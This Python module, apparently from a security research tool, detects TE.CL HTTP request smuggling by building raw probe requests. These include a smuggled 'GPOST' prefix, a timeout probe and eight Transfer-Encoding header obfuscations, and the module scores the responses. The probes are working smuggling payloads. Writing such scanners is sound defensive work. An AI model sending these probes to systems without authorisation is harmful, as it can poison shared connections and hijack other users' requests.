"""
TE.CL Detection Module.

Detects Transfer-Encoding vs Content-Length smuggling.

Front-end uses Transfer-Encoding, Back-end uses Content-Length.

Author: V-8 Security Research Team
"""

import logging
from dataclasses import dataclass
from typing import Optional

logger = logging.getLogger(__name__)


@dataclass
class TECLResult:
    """TE.CL detection result."""
    is_vulnerable: bool
    confidence: float
    timing_diff: float
    evidence: str


class TECLDetector:
    """
    TE.CL Smuggling Detector.
    
    Detection Strategy:
    1. Send request where TE header is obfuscated
    2. Front-end sees TE, processes chunked
    3. Back-end ignores TE, uses CL
    4. CL is shorter than actual body
    5. Remaining bytes poison next request
    """
    
    def __init__(self, timeout: float = 10.0):
        self.timeout = timeout
    
    def build_probe(self, host: str, path: str = "/") -> bytes:
        """Build TE.CL probe request."""
        smuggled = (
            f"GPOST {path} HTTP/1.1\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 15\r\n"
            f"\r\n"
            f"x=1"
        )
        
        chunk_size = hex(len(smuggled))[2:]
        
        return (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 4\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"{chunk_size}\r\n"
            f"{smuggled}\r\n"
            f"0\r\n"
            f"\r\n"
        ).encode()
    
    def build_timeout_probe(self, host: str, path: str = "/") -> bytes:
        """Build TE.CL probe that causes backend timeout."""
        # Back-end expects more data based on CL
        return (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Length: 6\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"0\r\n"
            f"\r\n"
            f"X"
        ).encode()
    
    def build_obfuscated_probes(self, host: str, path: str = "/") -> list:
        """Build TE.CL probes with various TE obfuscations."""
        obfuscations = [
            "Transfer-Encoding: chunked\r\nTransfer-Encoding: x",  # Double TE
            "Transfer-Encoding:\tchunked",  # Tab
            "Transfer-Encoding : chunked",  # Space before colon
            "Transfer-Encoding: chunked\r\n ",  # Continuation line
            "Transfer-Encoding: xchunked",  # Prepended x
            "Transfer-Encoding: chunked-ext",  # Extension
            "Transfer-encoding: chunked",  # Lowercase
            "TrAnSfEr-EnCoDiNg: cHuNkEd",  # Mixed case
        ]
        
        probes = []
        for obf in obfuscations:
            probe = (
                f"POST {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: 4\r\n"
                f"{obf}\r\n"
                f"\r\n"
                f"5c\r\n"
                f"GPOST {path} HTTP/1.1\r\n"
                f"Content-Length: 10\r\n"
                f"\r\n"
                f"x=1\r\n"
                f"0\r\n"
                f"\r\n"
            ).encode()
            probes.append(probe)
        
        return probes
    
    def analyze_response(
        self,
        follow_up_response: bytes,
        follow_up_time: float,
        baseline_time: float
    ) -> TECLResult:
        """Analyze follow-up response for TE.CL indicators."""
        timing_diff = follow_up_time - baseline_time
        
        indicators = []
        confidence = 0.0
        
        # TE.CL typically causes backend to wait
        if timing_diff > 5.0:
            indicators.append(f"Timeout: {timing_diff:.1f}s delay")
            confidence += 0.5
        
        # Error indicating poisoned request
        if b"400" in follow_up_response:
            indicators.append("400 response")
            confidence += 0.2
        
        if b"GPOST" in follow_up_response:
            indicators.append("Smuggled prefix echoed")
            confidence += 0.5
        
        is_vulnerable = confidence >= 0.5
        evidence = "; ".join(indicators) if indicators else "No indicators"
        
        return TECLResult(
            is_vulnerable=is_vulnerable,
            confidence=min(confidence, 1.0),
            timing_diff=timing_diff,
            evidence=evidence,
        )


__all__ = ['TECLDetector', 'TECLResult']
